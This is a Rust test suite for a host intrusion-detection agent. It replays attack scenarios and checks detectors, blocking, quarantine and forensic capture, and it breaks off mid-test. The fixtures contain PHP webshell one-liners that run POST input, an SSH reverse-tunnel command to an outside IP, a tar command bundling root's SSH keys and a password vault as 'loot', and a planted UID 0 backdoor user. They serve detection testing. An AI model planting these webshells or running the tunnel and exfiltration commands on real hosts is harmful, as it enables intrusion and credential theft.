use crate::active_response::apply_active_response;
use crate::attack_fingerprint::{enrich_and_persist_findings, VERDICT_BENIGN, VERDICT_MALICIOUS};
use crate::baseline::{diff_snapshots, BaselineSnapshot};
use crate::detectors::default_detectors;
use crate::detectors::ssh_rules::SshDetector;
use crate::detectors::web_rules::WebDetector;
use crate::detectors::{DetectContext, Detector, EventIndex};
use crate::risk_score;
use crate::storage::SqliteStore;
use sentinel_core::{evidence_value, RawEvent, SentinelConfig};
use std::collections::BTreeSet;
use std::sync::Arc;

struct ReplayScenario {
    name: &'static str,
    config: SentinelConfig,
    events: Vec<RawEvent>,
    expected_rules: Vec<&'static str>,
    forbidden_rules: Vec<&'static str>,
}

impl ReplayScenario {
    fn run(&self) -> Vec<sentinel_core::Finding> {
        let ctx = DetectContext::new(Arc::new(self.config.clone()));
        let index = EventIndex::new(&self.events);
        let mut findings = Vec::new();
        for detector in default_detectors() {
            findings.extend(detector.detect_indexed(&self.events, &index, &ctx));
        }
        for finding in &mut findings {
            finding.normalize_evidence();
        }
        findings
    }

    fn assert_expected(&self) {
        let findings = self.run();
        let rule_ids = findings
            .iter()
            .map(|finding| finding.rule_id.as_str())
            .collect::<BTreeSet<_>>();
        for expected in &self.expected_rules {
            assert!(
                rule_ids.contains(expected),
                "scenario {} expected rule {}, got {:?}",
                self.name,
                expected,
                rule_ids
            );
        }
        for forbidden in &self.forbidden_rules {
            assert!(
                !rule_ids.contains(forbidden),
                "scenario {} forbids rule {}, got {:?}",
                self.name,
                forbidden,
                rule_ids
            );
        }
    }
}

#[test]
fn scenario_web_rotating_ip_clusters_by_method_not_ip() -> Result<(), Box<dyn std::error::Error>> {
    let temp = tempfile::NamedTempFile::new()?;
    let store = SqliteStore::open(temp.path())?;
    let config = SentinelConfig::default();
    let mut first = web_probe_findings("8.8.8.8", "/.env?token=123", &config);
    let mut second = web_probe_findings("1.1.1.1", "/.env?token=999", &config);

    risk_score::enrich_findings(&mut first);
    risk_score::enrich_findings(&mut second);
    enrich_and_persist_findings(&mut first, &config, &store)?;
    enrich_and_persist_findings(&mut second, &config, &store)?;

    let fingerprints = store.list_attack_fingerprints(10)?;

    assert_eq!(fingerprints.len(), 1);
    assert_eq!(fingerprints[0].kind, "web_probe");
    assert_eq!(fingerprints[0].source_ips.len(), 2);
    Ok(())
}

#[test]
fn scenario_benign_fingerprint_feedback_prevents_block() -> Result<(), Box<dyn std::error::Error>> {
    let temp = tempfile::NamedTempFile::new()?;
    let store = SqliteStore::open(temp.path())?;
    let mut config = SentinelConfig::default();
    config.active_response.enabled = true;
    config.active_response.web_probe_block_threshold = 1;

    let mut first = web_probe_findings("8.8.8.8", "/.git/config", &config);
    risk_score::enrich_findings(&mut first);
    enrich_and_persist_findings(&mut first, &config, &store)?;
    let fingerprint_id = store.list_attack_fingerprints(10)?[0].id.clone();
    assert!(store.set_attack_fingerprint_verdict(&fingerprint_id, VERDICT_BENIGN)?);

    let mut second = web_probe_findings("8.8.4.4", "/.git/config", &config);
    risk_score::enrich_findings(&mut second);
    enrich_and_persist_findings(&mut second, &config, &store)?;
    assert_eq!(
        evidence_value(&second[0].evidence, "attack_fingerprint_verdict"),
        Some(VERDICT_BENIGN)
    );

    let report = apply_active_response(&second, &config, &store)?;

    assert_eq!(report.planned_blocks, 0);
    Ok(())
}

#[test]
fn scenario_malicious_fingerprint_still_respects_allowlist(
) -> Result<(), Box<dyn std::error::Error>> {
    let temp = tempfile::NamedTempFile::new()?;
    let store = SqliteStore::open(temp.path())?;
    let mut config = SentinelConfig::default();
    config.active_response.enabled = true;
    config.active_response.web_probe_block_threshold = 99;

    let mut first = web_probe_findings("8.8.8.8", "/.git/config", &config);
    risk_score::enrich_findings(&mut first);
    enrich_and_persist_findings(&mut first, &config, &store)?;
    let fingerprint_id = store.list_attack_fingerprints(10)?[0].id.clone();
    assert!(store.set_attack_fingerprint_verdict(&fingerprint_id, VERDICT_MALICIOUS)?);

    let mut second = web_probe_findings("8.8.4.4", "/.git/config", &config);
    risk_score::enrich_findings(&mut second);
    enrich_and_persist_findings(&mut second, &config, &store)?;
    assert_eq!(
        evidence_value(&second[0].evidence, "attack_fingerprint_action_hint"),
        Some("block")
    );

    config.allowlist.ips.push("8.8.4.4".to_string());
    let report = apply_active_response(&second, &config, &store)?;

    assert_eq!(report.planned_blocks, 0);
    Ok(())
}

#[test]
fn scenario_trusted_admin_ssh_success_is_negative_case() {
    let mut config = SentinelConfig::default();
    config.ssh.alert_on_trusted_admin_login = false;
    config.ssh.trusted_admin_ips.push("8.8.8.8".to_string());
    let events = vec![RawEvent::new("ssh", "ssh_auth")
        .with_field("source_ip", "8.8.8.8")
        .with_field("user", "root")
        .with_field("method", "publickey")
        .with_field("outcome", "success")];
    let ctx = DetectContext::new(Arc::new(config));
    let index = EventIndex::new(&events);

    let findings = SshDetector.detect_indexed(&events, &index, &ctx);

    assert!(findings.is_empty());
}

#[test]
fn replay_suspicious_listener_on_expected_port_still_alerts() {
    ReplayScenario {
        name: "hidden listener behind 443",
        config: SentinelConfig::default(),
        events: vec![
            RawEvent::new("network", "listening_socket")
                .with_field("protocol", "tcp")
                .with_field("local_addr", "0.0.0.0")
                .with_field("local_port", "443")
                .with_field("pid", "42")
                .with_field("process_name", ".nginx")
                .with_field("executable", "/usr/local/bin/.nginx")
                .with_field("cmdline", "/usr/local/bin/.nginx --serve"),
            RawEvent::new("process", "process_snapshot")
                .with_field("pid", "42")
                .with_field("name", ".nginx")
                .with_field("exe_path", "/usr/local/bin/.nginx")
                .with_field("parent_name", "bash")
                .with_field("euid", "0"),
            RawEvent::new("network", "outbound_connection")
                .with_field("pid", "42")
                .with_field("remote_addr", "8.8.8.8")
                .with_field("remote_port", "443")
                .with_field("remote_public", "true"),
        ],
        expected_rules: vec!["NET-003", "PROC-005"],
        forbidden_rules: vec![],
    }
    .assert_expected();
}

#[test]
fn replay_plain_service_fanout_is_negative_case() {
    let mut events = vec![
        RawEvent::new("network", "listening_socket")
            .with_field("protocol", "tcp")
            .with_field("local_addr", "0.0.0.0")
            .with_field("local_port", "443")
            .with_field("pid", "42")
            .with_field("process_name", "api")
            .with_field("executable", "/usr/local/bin/api")
            .with_field("cmdline", "/usr/local/bin/api"),
        RawEvent::new("process", "process_snapshot")
            .with_field("pid", "42")
            .with_field("name", "api")
            .with_field("exe_path", "/usr/local/bin/api")
            .with_field("parent_name", "systemd")
            .with_field("euid", "0")
            .with_field("socket_fd_count", "64"),
    ];
    for index in 1..=14 {
        events.push(
            RawEvent::new("network", "outbound_connection")
                .with_field("pid", "42")
                .with_field("remote_addr", format!("8.8.4.{index}"))
                .with_field("remote_port", "443")
                .with_field("remote_public", "true"),
        );
    }
    ReplayScenario {
        name: "plain service with outbound fanout",
        config: SentinelConfig::default(),
        events,
        expected_rules: vec![],
        forbidden_rules: vec!["NET-003", "PROC-005"],
    }
    .assert_expected();
}

#[test]
fn replay_authorized_keys_semantic_drift_alerts() {
    let previous = BaselineSnapshot::from_events(&[RawEvent::new("file", "file_snapshot")
        .with_field("path", "/root/.ssh/authorized_keys")
        .with_field("hash", "old")
        .with_field("semantic_kind", "authorized_keys")
        .with_field("semantic_hash", "semantic-old")
        .with_field("semantic_summary", "keys=1")]);
    let current = BaselineSnapshot::from_events(&[RawEvent::new("file", "file_snapshot")
        .with_field("path", "/root/.ssh/authorized_keys")
        .with_field("hash", "new")
        .with_field("semantic_kind", "authorized_keys")
        .with_field("semantic_hash", "semantic-new")
        .with_field("semantic_summary", "keys=2 options=from")]);
    ReplayScenario {
        name: "authorized_keys semantic drift",
        config: SentinelConfig::default(),
        events: diff_snapshots(&previous, &current),
        expected_rules: vec!["SSH-005"],
        forbidden_rules: vec!["FILE-001"],
    }
    .assert_expected();
}

fn web_probe_findings(
    ip: &str,
    path: &str,
    config: &SentinelConfig,
) -> Vec<sentinel_core::Finding> {
    let events = vec![RawEvent::new("web", "web_access")
        .with_field("ip", ip)
        .with_field("method", "GET")
        .with_field("path", path)
        .with_field("status", "404")];
    let ctx = DetectContext::new(Arc::new(config.clone()));
    let index = EventIndex::new(&events);
    let mut findings = WebDetector.detect_indexed(&events, &index, &ctx);
    for finding in &mut findings {
        finding.normalize_evidence();
    }
    findings
}

#[test]
fn at07_at08_and_at11_ssh_allowlist_and_uid0_package_non_auto_trust() {
    // AT-08: allowlisted IP never planned for block even under high threshold breach
    let temp = tempfile::NamedTempFile::new().expect("temp");
    let store = SqliteStore::open(temp.path()).expect("store");
    let mut config = SentinelConfig::default();
    config.active_response.enabled = true;
    config.active_response.strategy = "observe".to_string();
    config.active_response.ssh_failed_login_block_threshold = 5;
    config.allowlist.ips.push("1.1.1.1".to_string());

    let allow_events = vec![RawEvent::new("ssh", "ssh_auth_aggregate")
        .with_field("source_ip", "1.1.1.1")
        .with_field("user", "root")
        .with_field("method", "password")
        .with_field("outcome", "failure")
        .with_field("failure_count", "20")];
    let ctx = DetectContext::new(Arc::new(config.clone()));
    let index = EventIndex::new(&allow_events);
    let mut findings = SshDetector.detect_indexed(&allow_events, &index, &ctx);
    risk_score::enrich_findings(&mut findings);
    let report = apply_active_response(&findings, &config, &store).expect("ar");
    assert_eq!(report.planned_blocks, 0);

    // Non-allowlisted public attacker meeting threshold IS planned for block
    let attacker_events = vec![RawEvent::new("ssh", "ssh_auth_aggregate")
        .with_field("source_ip", "8.8.8.8")
        .with_field("user", "root")
        .with_field("method", "password")
        .with_field("outcome", "failure")
        .with_field("failure_count", "20")];
    let index2 = EventIndex::new(&attacker_events);
    let mut attacker_findings = SshDetector.detect_indexed(&attacker_events, &index2, &ctx);
    risk_score::enrich_findings(&mut attacker_findings);
    let report2 = apply_active_response(&attacker_findings, &config, &store).expect("ar2");
    assert!(report2.planned_blocks >= 1);

    // AT-11: package manager activity never auto-trusts UID 0 or authorized_keys changes
    let events = vec![
        RawEvent::new("package_manager", "package_activity")
            .with_field("manager", "apt")
            .with_field("action", "upgrade")
            .with_field("package", "openssh-server"),
        RawEvent::new("users", "user_created")
            .with_field("name", "backdoor0")
            .with_field("uid", "0")
            .with_field("home", "/root")
            .with_field("shell", "/bin/sh"),
    ];
    ReplayScenario {
        name: "AT-11 package upgrade does not trust UID 0",
        config,
        events,
        expected_rules: vec!["USER-002"],
        forbidden_rules: vec![],
    }
    .assert_expected();
}

#[tokio::test]
async fn at12_unreadable_ssh_logs_and_missing_root_never_false_pass() {
    let temp = tempfile::tempdir().expect("tempdir");
    let mut config = SentinelConfig::default();
    config.storage.path = temp.path().join("agent.db");
    config.ssh.auth_log_paths = vec![std::path::PathBuf::from("/var/log/nonexistent-auth.log")];

    let store = SqliteStore::open(&config.storage.path).expect("store");
    let checks = crate::sca::evaluate_sca(
        &config,
        temp.path(),
        &[],
        &["ssh_log: permission denied reading /var/log/auth.log".to_string()],
        Some(&store),
    );
    let sca11 = checks
        .iter()
        .find(|c| c.check_id == "SCA-011")
        .expect("sca11");
    assert_eq!(sca11.status, crate::sca::ScaStatus::Fail);

    let sca12 = checks
        .iter()
        .find(|c| c.check_id == "SCA-012")
        .expect("sca12");
    assert_eq!(sca12.status, crate::sca::ScaStatus::Fail);
}

#[test]
fn at13_unresolved_trusted_proxy_xff_does_not_block_proxy_ip() {
    let temp = tempfile::NamedTempFile::new().expect("temp");
    let store = SqliteStore::open(temp.path()).expect("store");
    let mut config = SentinelConfig::default();
    config.active_response.enabled = true;
    config.web.trusted_proxy_cidrs = vec!["198.51.100.10".to_string()];

    // Proxy itself is 198.51.100.10 and client_ip is unresolved/forged -> never block proxy IP
    let findings = web_probe_findings("198.51.100.10", "/.env", &config);
    let report = apply_active_response(&findings, &config, &store).expect("ar");
    assert_eq!(report.planned_blocks, 0);
}

#[tokio::test]
async fn replay_incident_stage1_webroot_default_fim_and_access_log_off() {
    use crate::collectors::file_integrity::FileIntegrityCollector;
    use crate::collectors::{CollectContext, Collector};
    use crate::detectors::file_rules::FileDetector;
    use std::fs;

    let temp = tempfile::tempdir().expect("tempdir");
    let root = temp.path();
    fs::create_dir_all(root.join("var/www/html/wp-content/uploads")).unwrap();
    fs::create_dir_all(root.join("etc/nginx/sites-enabled")).unwrap();
    fs::create_dir_all(root.join("var/log")).unwrap();
    fs::write(root.join("var/log/auth.log"), "").unwrap();

    // Benign WordPress core PHP file, dropped webshell, script in uploads dir, and access_log off
    fs::write(
        root.join("var/www/html/index.php"),
        "<?php echo 'hello world'; ?>\n",
    )
    .unwrap();
    fs::write(
        root.join("var/www/html/probe-check.php"),
        "<?php $p = proc_open($_POST['c'], [], $pipes); ?>\n",
    )
    .unwrap();
    fs::write(
        root.join("var/www/html/wp-content/uploads/avatar.php"),
        "<?php echo 'uploaded'; ?>\n",
    )
    .unwrap();
    fs::write(
        root.join("etc/nginx/sites-enabled/blog.conf"),
        "server {\n  listen 80;\n  access_log off;\n}\n",
    )
    .unwrap();

    let config = SentinelConfig::default();
    let cctx = CollectContext::new(Arc::new(config.clone())).with_scan_root(root.to_path_buf());
    let events = FileIntegrityCollector.collect(&cctx).await.expect("collect");
    let dctx = DetectContext::new(Arc::new(config.clone()));
    let findings = FileDetector.detect(&events, &dctx);

    assert!(
        findings.iter().any(|f| {
            f.rule_id == "FILE-002" && f.subject.replace('\\', "/").ends_with("/probe-check.php")
        }),
        "expected FILE-002 webshell detection for probe-check.php, got {:?}",
        findings
            .iter()
            .map(|f| (&f.rule_id, &f.subject))
            .collect::<Vec<_>>()
    );
    assert!(
        findings.iter().any(|f| {
            f.rule_id == "FILE-003"
                && f.subject
                    .replace('\\', "/")
                    .ends_with("/wp-content/uploads/avatar.php")
        }),
        "expected FILE-003 for PHP script in uploads dir"
    );
    assert!(
        !findings
            .iter()
            .any(|f| f.subject.replace('\\', "/").ends_with("/index.php")),
        "benign index.php must not false-alert"
    );

    let sca = crate::sca::evaluate_sca(&config, root, &[], &[], None);
    let sca11 = sca.iter().find(|c| c.check_id == "SCA-011").expect("sca11");
    assert_eq!(sca11.status, crate::sca::ScaStatus::Fail);
    assert!(sca11.evidence_summary.contains("access_log off"));
}

#[test]
fn replay_incident_stage2_gs1124_temp_scripts_reverse_tunnel_and_c2_contain() {
    let temp = tempfile::NamedTempFile::new().expect("temp");
    let store = SqliteStore::open(temp.path()).expect("store");
    let mut config = SentinelConfig::default();
    config.active_response.enabled = true;
    config.active_response.strategy = "observe".to_string();
    config.active_response.c2_outbound_auto_contain = true;

    let events = vec![
        RawEvent::new("process", "process_snapshot")
            .with_field("pid", "1001")
            .with_field("name", "python3")
            .with_field("exe_path", "/usr/bin/python3")
            .with_field("cmdline", "python3 /tmp/gs1124/socks.py")
            .with_field("parent_name", "php-fpm8.2"),
        RawEvent::new("network", "listening_socket")
            .with_field("protocol", "tcp")
            .with_field("local_addr", "127.0.0.1")
            .with_field("local_port", "17443")
            .with_field("pid", "1001")
            .with_field("process_name", "python3")
            .with_field("executable", "/usr/bin/python3")
            .with_field("cmdline", "python3 /tmp/gs1124/socks.py"),
        RawEvent::new("process", "process_snapshot")
            .with_field("pid", "1002")
            .with_field("name", "ssh")
            .with_field("exe_path", "/usr/bin/ssh")
            .with_field(
                "cmdline",
                "ssh -n -N -i /tmp/gs1124/id_ed -o StrictHostKeyChecking=accept-new -R 127.0.0.1:17443:127.0.0.1:17443 root@107.175.235.212",
            )
            .with_field("parent_name", "bash"),
    ];

    let scenario = ReplayScenario {
        name: "gs1124 webshell -> socks5 -> ssh reverse tunnel",
        config: config.clone(),
        events,
        expected_rules: vec!["PROC-001", "PROC-003", "PROC-007", "NET-003"],
        forbidden_rules: vec![],
    };
    scenario.assert_expected();
    let mut findings = scenario.run();
    risk_score::enrich_findings(&mut findings);

    let report = apply_active_response(&findings, &config, &store).expect("ar");
    assert!(
        report
            .block_actions
            .iter()
            .any(|action| action.ip.to_string() == "107.175.235.212"),
        "expected C2 IP 107.175.235.212 planned for containment, got {:?}",
        report.block_actions
    );
}

#[test]
fn replay_incident_stage3_ssh_fingerprint_trust_and_untrusted_root_block() {
    use crate::collectors::ssh::parse_ssh_line;

    let line = "Nov 24 11:53:55 debian sshd[1678239]: Accepted publickey for root from 60.177.42.227 port 48264 ssh2: RSA SHA256:bOXQT9o+Gpi2cYKawu8xCVLvbj4dQ0J2cSHVypR1gB4";
    let event = parse_ssh_line(line, "/var/log/auth.log").expect("parsed ssh line");
    assert_eq!(event.field("key_type"), Some("RSA"));
    assert_eq!(
        event.field("key_fingerprint"),
        Some("SHA256:bOXQT9o+Gpi2cYKawu8xCVLvbj4dQ0J2cSHVypR1gB4")
    );

    let temp = tempfile::NamedTempFile::new().expect("temp");
    let store = SqliteStore::open(temp.path()).expect("store");
    let mut config = SentinelConfig::default();
    config
        .ssh
        .trusted_admin_key_fingerprints
        .push("SHA256:ADMIN_TRUSTED_KEY_FINGERPRINT_00000000000".to_string());
    config.active_response.enabled = true;
    config.active_response.strategy = "observe".to_string();
    config.active_response.ssh_untrusted_root_login_block_enabled = true;

    let ctx = DetectContext::new(Arc::new(config.clone()));
    let mut findings = SshDetector.detect(&[event], &ctx);
    assert_eq!(findings.len(), 1);
    assert_eq!(findings[0].rule_id, "SSH-001");
    assert_eq!(findings[0].severity, sentinel_core::Severity::Critical);
    assert_eq!(
        evidence_value(&findings[0].evidence, "untrusted_key_fingerprint"),
        Some("true")
    );

    risk_score::enrich_findings(&mut findings);
    let report = apply_active_response(&findings, &config, &store).expect("ar");
    assert!(
        report
            .block_actions
            .iter()
            .any(|action| action.ip.to_string() == "60.177.42.227"),
        "expected untrusted root login IP 60.177.42.227 planned for block"
    );
}

#[test]
fn replay_incident_stage4_and_5_private_lateral_scan_mesh_agg_and_audit_exfil() {
    let config = SentinelConfig::default();
    let events = vec![
        // Private subnet scan hitting QingLong (5700), fnOS NAS (5666), and SSH (22)
        RawEvent::new("network", "outbound_connection")
            .with_field("socket_state", "syn_sent")
            .with_field("remote_addr", "192.168.3.8")
            .with_field("remote_port", "5700")
            .with_field("process_name", "python3")
            .with_field("pid", "555"),
        RawEvent::new("network", "outbound_connection")
            .with_field("socket_state", "syn_sent")
            .with_field("remote_addr", "192.168.3.150")
            .with_field("remote_port", "5666")
            .with_field("process_name", "python3")
            .with_field("pid", "555"),
        // Aggregated SSH failures from a compromised Tailscale peer
        RawEvent::new("ssh", "ssh_auth_aggregate")
            .with_field("outcome", "failure")
            .with_field("source_ip", "100.100.3.8")
            .with_field("failure_count", "6")
            .with_field("users", "root,admin"),
        // Short-lived auditd capture of database dump and credential archive
        RawEvent::new("auditd", "audit_exec")
            .with_field(
                "argv",
                "mysql -h 127.0.0.1 -uroot -e select table_name from information_schema.tables",
            )
            .with_field("exe", "/usr/bin/mysql")
            .with_field("comm", "mysql"),
        RawEvent::new("auditd", "audit_exec")
            .with_field("argv", "tar czf /tmp/loot1.tgz /root/.ssh /srv/vaultwarden")
            .with_field("exe", "/usr/bin/tar")
            .with_field("comm", "tar"),
    ];

    ReplayScenario {
        name: "private lateral scan, mesh aggregate brute force, and audit exfil",
        config,
        events,
        expected_rules: vec!["MESH-001", "MESH-003", "AUDIT-003"],
        forbidden_rules: vec![],
    }
    .assert_expected();
}

#[test]
fn replay_stage6_unencrypted_ssh_key_mysql_secure_file_priv_and_auditd_sca() {
    use crate::collectors::file_integrity::is_unencrypted_ssh_private_key_header;
    use std::fs;

    let unencrypted_pem = "-----BEGIN RSA PRIVATE KEY-----\nMIIEowIBAAKCAQEAtesttesttesttest\n";
    let encrypted_pem =
        "-----BEGIN RSA PRIVATE KEY-----\nProc-Type: 4,ENCRYPTED\nDEK-Info: AES-128-CBC,00112233\n";
    assert!(is_unencrypted_ssh_private_key_header(unencrypted_pem));
    assert!(!is_unencrypted_ssh_private_key_header(encrypted_pem));

    let temp = tempfile::tempdir().expect("tempdir");
    let root = temp.path();
    fs::create_dir_all(root.join("root/.ssh")).unwrap();
    fs::write(root.join("root/.ssh/id_rsa"), unencrypted_pem).unwrap();
    fs::create_dir_all(root.join("etc/mysql/mysql.conf.d")).unwrap();
    fs::write(
        root.join("etc/mysql/mysql.conf.d/mysqld.cnf"),
        "[mysqld]\nbind-address = 127.0.0.1\n",
    )
    .unwrap();

    let cfg = SentinelConfig::default();
    let checks = crate::sca::evaluate_sca(&cfg, root, &[], &[], None);
    assert_eq!(
        checks.iter().find(|c| c.check_id == "SCA-020").unwrap().status,
        crate::sca::ScaStatus::Fail
    );
    assert_eq!(
        checks.iter().find(|c| c.check_id == "SCA-021").unwrap().status,
        crate::sca::ScaStatus::Fail
    );
    assert_eq!(
        checks.iter().find(|c| c.check_id == "SCA-022").unwrap().status,
        crate::sca::ScaStatus::Fail
    );

    // Harden all three: encrypted key (with 0700/0600 perms on Unix), secure_file_priv=NULL, readable audit.log
    fs::write(root.join("root/.ssh/id_rsa"), encrypted_pem).unwrap();
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        fs::set_permissions(root.join("root/.ssh"), fs::Permissions::from_mode(0o700)).unwrap();
        fs::set_permissions(
            root.join("root/.ssh/id_rsa"),
            fs::Permissions::from_mode(0o600),
        )
        .unwrap();
    }
    fs::write(
        root.join("etc/mysql/mysql.conf.d/mysqld.cnf"),
        "[mysqld]\nsecure_file_priv = NULL\n",
    )
    .unwrap();
    fs::create_dir_all(root.join("var/log/audit")).unwrap();
    fs::write(root.join("var/log/audit/audit.log"), "").unwrap();

    let checks2 = crate::sca::evaluate_sca(&cfg, root, &[], &[], None);
    assert_eq!(
        checks2
            .iter()
            .find(|c| c.check_id == "SCA-020")
            .unwrap()
            .status,
        crate::sca::ScaStatus::Pass
    );
    assert_eq!(
        checks2
            .iter()
            .find(|c| c.check_id == "SCA-021")
            .unwrap()
            .status,
        crate::sca::ScaStatus::Pass
    );
    assert_eq!(
        checks2
            .iter()
            .find(|c| c.check_id == "SCA-022")
            .unwrap()
            .status,
        crate::sca::ScaStatus::Pass
    );
}

#[test]
fn v4_host_killchain_correlation_l4_containment_and_forensic_snapshot() {
    use crate::forensics::capture_forensic_snapshot;
    use crate::incident::{correlate_findings, correlate_host_killchain, HOST_KILLCHAIN_RULE_ID};

    let temp_dir = tempfile::tempdir().expect("tempdir");
    let store = SqliteStore::open(temp_dir.path().join("agent.db")).expect("store");
    let mut config = SentinelConfig::default();
    config.agent.data_dir = temp_dir.path().to_path_buf();
    config.agent.resource_profile = "lite".to_string();
    assert_eq!(config.agent.web_root_scan_file_limit(), 2048);
    assert_eq!(config.agent.effective_scan_interval_seconds(), 120);

    // Build cross-subject findings from 4 independent stages (file, process, C2 IP, SSH IP)
    let events = vec![
        RawEvent::new("file", "file_snapshot")
            .with_field("path", "/var/www/html/probe-check.php")
            .with_field("extension", "php")
            .with_field("is_web_path", "true")
            .with_field("content_markers", "proc_open,php_post_input")
            .with_field("size", "128"),
        RawEvent::new("process", "process_snapshot")
            .with_field("pid", "77")
            .with_field("name", "ssh")
            .with_field("exe_path", "/usr/bin/ssh")
            .with_field(
                "cmdline",
                "ssh -n -N -i /tmp/gs1124/id_ed -R 127.0.0.1:17443:127.0.0.1:17443 root@107.175.235.212",
            )
            .with_field("parent_name", "php-fpm8.2"),
        RawEvent::new("ssh", "ssh_auth")
            .with_field("outcome", "success")
            .with_field("method", "publickey")
            .with_field("user", "root")
            .with_field("source_ip", "60.177.42.227")
            .with_field("key_fingerprint", "SHA256:bOXQT9o+test"),
        RawEvent::new("network", "outbound_connection")
            .with_field("socket_state", "syn_sent")
            .with_field("remote_addr", "100.100.3.150")
            .with_field("remote_port", "5666")
            .with_field("process_name", "python3")
            .with_field("pid", "88"),
    ];

    let scenario = ReplayScenario {
        name: "v4 full host killchain across 4 distinct subjects",
        config: config.clone(),
        events: events.clone(),
        expected_rules: vec!["FILE-002", "PROC-003", "PROC-007", "SSH-001", "MESH-001"],
        forbidden_rules: vec![],
    };
    let mut findings = scenario.run();
    let chain = correlate_host_killchain(&findings, &config)
        .expect("must synthesize CHAIN-001 host kill-chain");
    assert_eq!(chain.rule_id, HOST_KILLCHAIN_RULE_ID);
    assert_eq!(chain.severity, sentinel_core::Severity::Critical);
    let ips = evidence_value(&chain.evidence, "associated_ips").unwrap_or("");
    assert!(ips.contains("107.175.235.212"));
    assert!(ips.contains("60.177.42.227"));
    findings.push(chain);

    let incidents = correlate_findings(&findings, &config);
    assert!(
        incidents
            .iter()
            .any(|inc| inc.correlation.method == "host_killchain"
                && inc.severity == sentinel_core::Severity::Critical),
        "expected host_killchain critical incident"
    );

    // Under L1 (alert-only), active response observes without firewall writes
    config.active_response.enabled = true;
    config.active_response.defense_level = "L1".to_string();
    let l1_report = apply_active_response(&findings, &config, &store).expect("L1 ar");
    assert_eq!(l1_report.applied_blocks, 0);

    // Under L4 + observe strategy preview, CHAIN-001 associated IPs are planned for containment
    config.active_response.defense_level = "L4".to_string();
    config.active_response.strategy = "observe".to_string();
    let l4_preview = apply_active_response(&findings, &config, &store).expect("L4 ar");
    assert!(
        l4_preview
            .block_actions
            .iter()
            .any(|a| a.ip.to_string() == "107.175.235.212"),
        "L4 must include C2 IP in kill-chain containment"
    );
    assert!(
        l4_preview
            .block_actions
            .iter()
            .any(|a| a.ip.to_string() == "60.177.42.227"),
        "L4 must include attacker SSH IP in kill-chain containment"
    );

    // Forensic snapshot must be written with valid SHA-256 digest
    let receipt = capture_forensic_snapshot(&config, &findings, &incidents, &l4_preview, &events)
        .expect("forensic capture")
        .expect("receipt expected on CHAIN-001");
    assert!(receipt.path.exists());
    assert_eq!(receipt.sha256.len(), 64);
    assert_eq!(receipt.trigger_reason, "host_killchain_detected");
}

#[tokio::test]
async fn v4_auto_discovers_custom_webroot_and_detects_pam_persistence() {
    use crate::collectors::file_integrity::{
        discover_web_roots_from_configs, FileIntegrityCollector,
    };
    use crate::collectors::persistence::PersistenceCollector;
    use crate::collectors::{CollectContext, Collector};
    use crate::detectors::file_rules::FileDetector;
    use crate::detectors::persistence_rules::PersistenceDetector;
    use std::fs;

    let temp = tempfile::tempdir().expect("tempdir");
    let root = temp.path();

    // Custom 1Panel/Nginx site path outside default web_roots
    fs::create_dir_all(root.join("etc/nginx/conf.d")).unwrap();
    fs::write(
        root.join("etc/nginx/conf.d/custom-site.conf"),
        "server {\n  listen 80;\n  root /opt/custom-sites/blog;\n}\n",
    )
    .unwrap();
    fs::create_dir_all(root.join("opt/custom-sites/blog")).unwrap();
    fs::write(
        root.join("opt/custom-sites/blog/evil.php"),
        "<?php eval(base64_decode($_POST['x'])); ?>\n",
    )
    .unwrap();

    // PAM & user systemd timer persistence
    fs::create_dir_all(root.join("etc/pam.d")).unwrap();
    fs::write(root.join("etc/pam.d/sshd"), "auth required pam_unix.so\n").unwrap();
    fs::create_dir_all(root.join("home/ops/.config/systemd/user")).unwrap();
    fs::write(
        root.join("home/ops/.config/systemd/user/sync.timer"),
        "[Timer]\nOnBootSec=1min\n",
    )
    .unwrap();

    let discovered = discover_web_roots_from_configs(root);
    assert!(discovered.contains(&std::path::PathBuf::from("/opt/custom-sites/blog")));

    let config = SentinelConfig::default();
    let cctx = CollectContext::new(Arc::new(config.clone())).with_scan_root(root.to_path_buf());
    let fim_events = FileIntegrityCollector.collect(&cctx).await.expect("fim");
    let dctx = DetectContext::new(Arc::new(config.clone()));
    let fim_findings = FileDetector.detect(&fim_events, &dctx);
    assert!(
        fim_findings
            .iter()
            .any(|f| f.rule_id == "FILE-002" && f.subject.replace('\\', "/").ends_with("/evil.php")),
        "auto-discovered custom webroot webshell must trigger FILE-002"
    );

    let persist_events = PersistenceCollector.collect(&cctx).await.expect("persist");
    assert!(persist_events
        .iter()
        .any(|e| e.field("type") == Some("pam")
            && e.field("path")
                .is_some_and(|p| p.replace('\\', "/").ends_with("/etc/pam.d/sshd"))));
    assert!(persist_events.iter().any(|e| {
        e.field("type") == Some("systemd")
            && e.field("path")
                .is_some_and(|p| p.replace('\\', "/").ends_with("/sync.timer"))
    }));

    // Simulate PAM baseline modification -> PERSIST-004
    let pam_diff = RawEvent::new("baseline", "persistence_modified")
        .with_field("type", "pam")
        .with_field("path", "/etc/pam.d/sshd")
        .with_field("previous_hash", "aaa")
        .with_field("current_hash", "bbb");
    let pam_findings = PersistenceDetector.detect(&[pam_diff], &dctx);
    assert!(pam_findings.iter().any(|f| f.rule_id == "PERSIST-004"));
}

#[test]
fn v4_phase2_reversible_quarantine_isolate_restore_purge_and_system_path_guard() {
    use crate::forensics::{capture_forensic_snapshot, list_forensic_snapshots};
    use crate::quarantine::{
        list_quarantined_files, purge_quarantined_file, quarantine_file_with_scan_root,
        restore_quarantined_file,
    };
    use std::fs;

    let temp = tempfile::tempdir().expect("tempdir");
    let scan_root = temp.path().join("host");
    let data_dir = temp.path().join("data");
    fs::create_dir_all(scan_root.join("www/wwwroot/blog")).unwrap();
    fs::create_dir_all(scan_root.join("etc")).unwrap();

    let webshell = scan_root.join("www/wwwroot/blog/shell.php");
    let payload = b"<?php @eval($_POST['cmd']); ?>\n";
    fs::write(&webshell, payload).unwrap();

    let etc_file = scan_root.join("etc/passwd");
    fs::write(&etc_file, b"root:x:0:0:root:/root:/bin/bash\n").unwrap();

    let mut config = SentinelConfig::default();
    config.agent.data_dir = data_dir;
    config.file_integrity.auto_discover_web_roots = false;

    // 1. Refuse files outside configured web_roots / temp dirs (e.g. /etc/passwd)
    let err = quarantine_file_with_scan_root(&config, &scan_root, &etc_file, "test", "FILE-001")
        .expect_err("must refuse non-webroot system file");
    assert!(etc_file.exists(), "refused file must remain untouched");
    assert!(
        err.to_string().contains("web_root") || err.to_string().contains("protected"),
        "unexpected error: {err}"
    );

    // 2. Quarantine suspected webshell safely
    let entry = quarantine_file_with_scan_root(
        &config,
        &scan_root,
        &webshell,
        "suspected webshell",
        "FILE-002",
    )
